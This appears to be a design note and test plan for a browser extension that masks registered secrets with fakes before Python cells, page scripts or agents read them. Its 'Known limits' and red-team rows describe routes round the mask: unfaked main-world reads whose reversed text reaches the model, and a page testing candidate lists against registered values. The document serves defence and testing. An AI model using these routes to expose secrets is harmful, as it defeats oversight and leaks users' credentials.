**Who is served, and through what.**

| Code | Reaches values through |
| --- | --- |
| a Python cell: a worker-built run's `python_exec`, a page's `ml.pythonExec` (a page script, or a page-built run's tool), the Python bench | the wire (`onMlCall` → `serveWireCall` → `answerOf`), and the offscreen document's read of a stored table |
| a survey (the read-only dialect in the worker) | `workerReadonlyMl`: its members, `dereference` through `derefWhole`, a stored table's columns through `columnsFor` |
| an approved `exec` in an isolated world | `iso-channel.ts`: `deref` (`wholeDerefFor`, `derefWhole`), `columns` (`readStoredColumns`), `settings`, `sh`, `fs` |
| an approved `exec` in the page's main world | its pre-reads (`preReadsFor` with `whole` false: the resolver's preview) and `VALUE_COLUMNS` (`readStoredColumns`); the page's own `window.ml`, which is not faked (a stated limit, Known limits below) |

**Where the mask sits.** Each value is faked where it leaves the worker's hands, and the wire's answer is a catch-all
behind those places.

1. *`workerReadonlyMl`'s members* (`fakedMember`). Each answer is faked synchronously for a member that answers
   synchronously (`_fetchCached`): `getModel`, `config`, `models`, `capabilities`, `serverTools`, `ps`, `info`,
   `_fetchCached`, `settings`. The forms are read once before the members are built. A survey and the wire share this
   host, and an isolated exec's `settings` is faked the same way. The pure members (`pipe`, `jsonPath`, `schema`,
   `range`) answer only from the code's own arguments.
2. *`derefWhole`*. It fakes every read before any pipe runs: a stored whole text, an in-memory pointer, a table's
   preview and meta, an attached file. The run's resolver takes a `mask` (`tokenSink`'s fourth argument), which it
   applies to the pointer's value before `derefPipe` reads it. So a `grep` for the value finds no line, a pipe cannot be
   used to test the value one character at a time, and `lines a-b` counts over the text code reads. The model's
   dereference tool passes no mask, and its read is unchanged. A survey, the wire and an isolated exec read through
   `derefWhole`.
3. *`readStoredColumns`* (`sw-values.ts`). It takes the forms as a required argument, and each of its three callers
   passes its run's: a survey's `columnsFor`, an isolated exec's `columns`, and `VALUE_COLUMNS`. The decode stays cached
   as stored, and the cells are faked on each read. The column names are the caller's own, so they are not faked.
4. *`preReadsFor`'s main-world branch* (`sw-run-host.ts`). The resolver's preview is faked as `derefWhole`'s read is.
5. *The wire's answer* (`ml-wire-serve.ts` `answerOf`, through `ctx.fake`, `sw-ml-wire.ts` `wireFake`). This covers the
   first answer and the one after an `ask`: every string in the value in wire form, values and object keys alike, and a
   pointer answer's label.
   - This is what fakes the `table` member's rows and HTML: a page table, the fetch cache, a Sheet, a pointer's rows, a
     page's hoisted rows. It also fakes any member added later without being listed.
   - A value that 1 or 2 already faked passes unchanged. A fake can match a form only if the person registered the fake
     itself, and it is then faked again, which reveals nothing.
   - A stored table's key crosses as it is and is read in 6.
6. *The offscreen document's table read* (`table-answer.ts`, `tableAnswerBytes`, the `value` branch, through
   `table-fake.ts` `fakeStoredTable`). The forms come from `FILES_SECRET_FORMS` under the client's key. The store keeps
   what the server sent: delimited text, Arrow (file or stream) or Parquet.
   - *Delimited text* is faked in place with `fakeSecretBytes`.
   - *Arrow* is faked in place. apache-arrow's IPC reader hands out views onto the bytes it was given, and every fake
     has its value's byte length (a fake is drawn at the form's UTF-8 length, and a match that is not an occurrence
     becomes as many `*` bytes), so each value is overwritten where it lies and no offset moves. A match never spans two
     cells: text values are joined by NUL with no form holding NUL, and bytes are faked value by value, so a value split
     across two adjacent cells is not faked in either, which is the stated limit below, and no cell is changed by a
     match in its neighbour. Every column is decided by its Arrow TYPE (`table-fake.ts` `ARROW`), each type in exactly
     one list:
     - searched as text, joined, in place: Utf8, LargeUtf8;
     - searched as bytes, value by value, in place: Binary, LargeBinary, FixedSizeBinary;
     - searched, and a value in one refuses the read: Utf8View, BinaryView (their short values sit inside the views);
     - visited through their children, so each of the types above nested under them is handled as it is at the top:
       List, LargeList, FixedSizeList, Struct, Map, Union, and a Dictionary through its dictionary;
     - not searched: Null, Int, Float, Bool, Decimal, Date, Time, Timestamp, Interval, Duration (a stated limit, below);
     - any other type (run-end-encoded, a type added later) refuses the read.
     Nothing is decoded into rows or encoded again.
   - *Parquet* is handed over as it is when no string or binary cell holds a registered value: its string and binary
     columns are decoded with `hyparquet` and checked. When a cell does hold one, the whole table is decoded, faked, and
     handed to the cell as an Arrow IPC stream built from the decoded columns. The cell gets a table either way, never
     the file, so the change of carrier is not seen. The stream is built from typed arrays (`makeData`), because
     apache-arrow's builders compile code with `new Function`, which the extension's CSP forbids.
   - Faking inside the cell's interpreter is not an option: an approved cell runs any Python and could replace the
     masker first.
7. *A page-started cell's tables* (`sw-python.ts` `hoistedAsRead`). The worker hands back each hoisted table's data
   faked with the cell's fakes (`tablesRead`), and the page shows those in `inputTables` (`ml-python.ts`), not its own
   read. A stored table's preview, which the page held and the cell never read, is not shown.

*Joining.* `fakeStrings` and the Arrow values are faked in one call over their text joined by U+0000, then split. A
registered value may contain U+0000 (the registry refuses no character), so the join is made only when no form contains
U+0000, and the split's count is checked. If either check fails, each string is faked alone. Arrow values are copied
back by their offsets, not by a split, so a value holding a NUL byte keeps its place.

*Binary cells.* An Arrow Binary column, and a Parquet `BYTE_ARRAY` column with no string annotation (read as bytes,
`utf8: false`), are faked value by value with `fakeSecretBytes`. Bytes cannot be joined, since any byte may occur.

*Where a fake cannot be put.* The read is refused, and nothing is served unfaked, in these cases:
- A Parquet table holds a value and has a column with no lossless Arrow form here: a decimal, a date or time, an INT96,
  a fixed-length array, an integer of another width, or a nested or repeated column.
- An Arrow column's values were not read where they lie (a compressed body), a view type holds a value, or a column is
  of a type in none of the lists above.
- Either format has a column name, nested ones included, that holds a value.
- Metadata holds a value: an Arrow schema's or a field's metadata (key or value), or a Parquet file's key-value metadata
  (pandas' own among it). They reach the cell in the schema, where a fake cannot be put without rewriting it, so they
  are searched and refuse rather than being faked.

The refusal reads "ml.table(<source>): column <name> is <type>, which cannot be served with registered values replaced,
so this table is not read."

The same table holding no value reads as it is. The configured server URL is a form in every configured session, so "a
session with no forms" is not the condition: a cell that holds a value is.

*Object keys.* Two keys of one object can fake to the same text: two distinct values under 8 bytes, of one length, both
read as the same `*` run. They are not merged, and neither is dropped. The answer fails with "the answer has two keys at
<path> that read the same once registered values are replaced, so it is not read" (`FakedKeysClash`). A table's column
names are a list, so two such names are both kept, as written.

*Unreadable forms.* Every read in the list above fails with "the registered secrets could not be read, so this read is
withheld.", and no value crosses, as for an attached file.

**Dependencies.** None new: `hyparquet` and `apache-arrow` are already dependencies. Each is imported where a table is
read, but esbuild without code splitting puts both into `dist/offscreen.js`, as it does into `background.js`. That
bundle is 997 KB at this branch, against 270 KB on main at f750ae30 (measured 2026-11-30). The code is evaluated only
when a stored table is read, but the bytes are part of the offscreen document's load: it starts about 20 to 30 ms
later, read from the medians of six alternating runs on a shared machine (the PR's body has the figures).

**The cost** (measured 2026-11-30, Node on this laptop; 300,000 rows × 3 string columns and 1 integer column; F, the
session's form count, is 2):

| Source | What is done | Total |
| --- | --- | --- |
| delimited text | one `fakeSecretBytes` over the bytes | linear in size, one search |
| Arrow file or stream | the string values faked in place | about 0.07 s |
| Parquet, no cell holding a value | the string columns decoded and checked; the file handed over | the decode |
| Parquet, a cell holding a value | decode, fake, an Arrow IPC stream | about 0.32 s |

Joined faking costs about 0.3 µs a cell and is nearly flat in F (the 2026-11-29 measurement, `fakeSecretText` over
300,000 joined cells: 91 ms at F = 1, 117 ms at F = 200). The Arrow handed over in place of a Parquet file is
uncompressed and transferred to the Python worker, not copied.

A binary column in a cell (measured 2026-12-01, the built extension in Chromium on this laptop, three runs each; 300,000
rows, a binary column holding the value in one row and a string column, F = 2):

| `ml.table` of it, in the cell | With the value registered | With nothing registered | Faking a row |
| --- | --- | --- | --- |
| Parquet, a BYTE_ARRAY column | 4.2 s | 1.7 s | about 8.5 µs |
| Arrow, a Binary column | 2.3 s | 1.6 s | about 2.3 µs |

The whole `python_exec` step on the Parquet table, measured from the run (two runs each), takes 8.6 s with the value
registered and 6.1 s without; a cell that prints one line takes 4.3 s, with or without pandas imported. So faking is
about a third of that step, not most of it. On a runner about 1.75 times slower, such a cell crosses `python_exec`'s
15 s default and detaches, and the tool's answer is then the detach notice, not the cell's output. No runner's speed was
measured against this one, so whether CI's does is not known; the rows on these tables pass `expect_ms` so that it
does not decide them.

A text read whole (a `dereference` with no pipe, a stored text) is faked twice, once by `derefWhole`'s mask and once by
the wire's answer. Measured 2026-12-01, Node on this laptop, F = 2, median of five runs of 20:

| One faked megabyte | Per fake |
| --- | --- |
| ASCII, no match | 0.8 ms |
| one non-ASCII character, no match | 1.8 ms |
| mixed text with 100 matches | 2.6 ms |

A whole dereference of a stored megabyte through the wire, including the read and the copy, costs about 8 to 10 ms a
call (191 calls in a cell, ASCII and one non-ASCII character). Most of a fake is `byteString`, the bytes as one
character per byte for the native search. It first built that string from character codes, at about 12 ms a megabyte
and so 24 ms a call, and `tests/ml-wire.test.mjs`'s loop of unpiped dereferences ran past its 30 s cap on CI. It now
decodes natively: all-ASCII bytes as they are, any other bytes widened to UTF-16 code units 0 to 255.

**A cell a page started** (`ml.pythonExec` from a page script). The page supplied its hoisted rows, and it gets back the
cell's `stdout`, `value` and `inputTables` as the cell saw them: the fakes. Nothing is restored on the way back, for two
reasons:
- The worker cannot tell a page's own `pythonExec` from a page-built agent run's python tool. Both are `PYTHON_EXEC`
  from the page, and the run's loop, with its model, lives in the page (e4's rows 5 and 6). Exempting rows the page sent
  would leave row 5's escape open.
- Restoring would mean replacing each fake in page-bound output with its value. A page that shows the cell a fake it got
  elsewhere (a masked `/files` read printed back, a fake from an earlier answer) would then get the value back: a
  decoder for every fake.

**The cost (stated).**
- A page's own data that equals a registered value is computed on the fake. A page that needs its own rows exactly reads
  them itself, since it has them.
- A value under 8 bytes, and any match that is not an occurrence, reads as `*` at its length. So two distinct short
  values of one length compare equal in code, and a join, a group or a `set` on them merges them.
- A fake in code's output draws no pill and has no count line. Ruling 101 gives a fake no marker, so the person sees
  `RDCT…` in a result with nothing marking it. Marking it for the person is an open design, owner to be assigned by the
  coordinator. Finding a fake by matching text would break the pill's rule (a pill only at a recorded cut), since code
  that learned a session's fake can print it and forge a pill.
- A Parquet or Arrow table that holds a value and has a column of a type listed above, or a column name that holds a
  value, cannot be read by code at all.
- A page with an approved origin can test a list of strings against the registered values in one call. Its own
  `ml.pythonExec` hoists a table of candidates and prints it; each candidate that equals a registered form comes back
  as a fake, and one under 8 bytes as `*` at its length. The page learns that the candidate is registered, never under
  which name: a fake is `RDCT` and characters drawn from an HMAC, with nothing of the name in it. Two candidates that
  are different forms of one value get different fakes, so the page does not learn that they belong together. Each
  call's fakes are its own (`page:<handle>`, a new handle per cell), so a fake is not compared across calls. Attempts
  are not bounded. The scrub's known limits state the one-guess form (a page's own text quoted back in an error); this
  form tests a whole list per call, with no model in the loop. It stays a stated limit (Shane, 2026-12-01), and e4's
  oracle row pins it. A registry value is at least 8 characters (`REGISTRY_MIN_VALUE`), so a candidate equal to one
  always comes back as a fake; a `*` comes back only for a config field's shorter form (the server's host name, from 4
  characters, or the model filter's) or a GitHub token.

**Known limits.** This replaces, for code, "an approved script that reads it and transforms it before printing" (the
scrub's known limits above). Code reads every worker-served input faked, so a value it transforms is the fake. What
reaches code unfaked:
- A value no form matches: a value split across two cells or two answers, or a spelling not among its forms.
- A value held as a number, a decimal, a date or a boolean (an all-digit registered value in a number column, say):
  these columns are not searched, since the scrub matches text and such a cell is not text. A cell that prints one still
  crosses the output scrub, which matches its printed text.
- An error's text. It crosses through `forPage`, not through the fake, and holds only what the worker or the code wrote.
  In it a registered value reads as a bare `[REDACTED]` and a configured setting as its placeholder (`[server]`,
  `[API key]`), while an answer carries the fake.
- The live page, as stated above.
- The page's own `window.ml`, in an approved `exec` of a worker-built run that runs in the page's main world (a pointer
  named, `ml.current`, `ml.sh` or `ml.fs` send it to an isolated world instead). That world holds the page's
  `window.ml`, and the router answers it as it answers the page, unfaked: `FETCH_URL` (`ml.fetch`), `FETCH_SHEET` (a
  Sheet read by `ml.table`), `GET_CONFIG` (`ml.config`), `OLLAMA_PS` (`ml.ps`), `OLLAMA_INFO` (`ml.info`) and
  `LIST_SERVER_TOOLS` (`ml.serverTools`). So such code that fetches a text holding a value reads the value, and a
  transform of it reaches the model unmarked. Only its pre-reads and `VALUE_COLUMNS` are faked (the table above). A
  stated limit, pinned by `tests/e2e/main-world-ml-unfaked.spec.mjs`.

A value under 8 bytes reads as `*`.

**`ml.sh`.** Unchanged. `ml.sh.run`'s head and `ml.sh.read`'s range are already scrubbed to `[REDACTED:<NAME>]` markers
as they cross into the script (`sw-shell-call.ts` `scrubbedHead`, `forModel`; `shRead`, `scrubRange` then `forModel`,
and a binary range's bytes by `bytewise` substitution). They are counted in the answer's `scrubbed`. Their answers pass
the wire's mask, but a marker is not a form, so the mask finds nothing there and the markers stay.

**Upgrade.** Nothing stored changes. A value stored before this is read faked, and a pointer minted before this still
resolves: the resolver's mask is an optional fourth argument.

**Rows.**
- e4's red-team rows, written failing first, in `tests/e2e/redteam-code-reads-fakes.spec.mjs`. Every cell that reads
  the 300,000-row table passes `expect_ms` and fails on a detached answer, with the answer in the message.
  - 1a a page's own table reaches a worker cell as the fake;
  - 1b a URL in the run's fetch cache reaches a worker cell as the fake;
  - 1c a stored whole past the preview reaches a worker cell as the fake (row 250,000 of 300,000);
  - 1d a stored whole text through an awaited `ml.dereference` reaches a worker cell as the fake;
  - 1e the read-only members' strings reach a worker cell as the fake;
  - 1f a page-built run's python tool reads hoisted rows as the fake;
  - 1g an approved exec in an isolated world reads a pointer's value and columns as the fake;
  - 1h (stated limit) a page-hosted run's pointers are not faked: its main world reads the raw value, and the same read
    in a worker-hosted run is the fake;
  - 2 a stored table as delimited text, an Arrow file, an Arrow stream and Parquet is faked past the preview, and its
    other columns are untouched;
  - 3 a typed Parquet (a Decimal past float64's precision) is served exactly or refused naming the column and type;
  - 3b the same Parquet in a session with no forms reads as it is, every column exact;
  - 4 a Parquet BYTE_ARRAY column and an Arrow Binary column are faked value by value, other rows untouched (the cell's
    output is attached to the result);
  - 4b a registered value holding U+0000: every string is still faked, and the cell count is unchanged;
  - 5 a stored text read whole greps empty for the value, and its lines agree with the unfaked text;
  - 7 unreadable forms: every input fails, and no text of the value crosses;
  - 8 a page-started cell's stdout, value and `inputTables` carry the fake, and a fake the page sends back is not
    restored;
  - 9 (guard) a cell cannot climb into the worker's JavaScript, so the mask is the only path to the value;
  - 10 the spec states the live-page limit, and a page's own exec still reads the live DOM unmasked;
  - 11 (stated limit) a page's own `ml.pythonExec` hoists a candidate list and learns which candidates are registered.
- The main world's `window.ml` (stated limit, beside e4's 1h), in `tests/e2e/main-world-ml-unfaked.spec.mjs`: a
  worker-built run's exec in the page's main world fetches a text holding a registered value with `window.ml.fetch`,
  reads it unfaked, and its reversal reaches the model while the value itself does not; the spec names the six types.
- e4's per-type rows in `tests/redteam-arrow-types.test.mjs`, one per Arrow type id, enumerated from the library:
  - every concrete class reports one of the base ids this table decides, and the ids this library can write are exactly
    the decided ones (no type 22 exists here, and a Union cannot enter a schema, so no cell can receive one);
  - text types (Utf8, LargeUtf8): the cell is the fake, its neighbours and the buffer's length untouched, the value's
    bytes gone;
  - bytes types (Binary, LargeBinary, FixedSizeBinary): each value faked at its own length;
  - view types (Utf8View, BinaryView): a value in one refuses the read, naming the column and the type, never the value,
    and a clean one is served as it is;
  - containers (List, LargeList, FixedSizeList, Struct, Map): a value nested in one is faked, at any depth;
  - a Dictionary is faked through its dictionary: every entry, and the rows that use them;
  - unsearched types (Null, ints, floats, Bool, Decimal, dates, times, timestamps, durations, intervals) are
    byte-identical.
- The builder's rows are in `tests/code-reads-fakes.test.mjs`:
  - joining with and without U+0000 in a form;
  - the wire form;
  - two object keys that fake to the same text refused with the path, and two such column names kept;
  - an answer with nothing registered in it byte-identical to today's;
  - every `readStoredColumns` caller passes forms, every wire answer passes the mask, and each of `workerReadonlyMl`'s
    members is wrapped;
  - `ml.sh` markers unchanged;
  - a pipe on a pointer runs over the fake;
  - Arrow faked in place in each carrier, a dictionary's values, a Binary column, and a column named with a value
    refused (a compressed body is not tested: no codec is registered here to write one);
  - Parquet handed over as it is when clean, as Arrow when not, and refused naming a Decimal column;
  - the upgrade.
- `byteString` (`tests/secret-mask.test.mjs`): one character per byte on both paths, 0x80 to 0x9f, a leading 0xfe 0xff,
  and a megabyte each of ASCII, ASCII with one high byte, and mixed text.
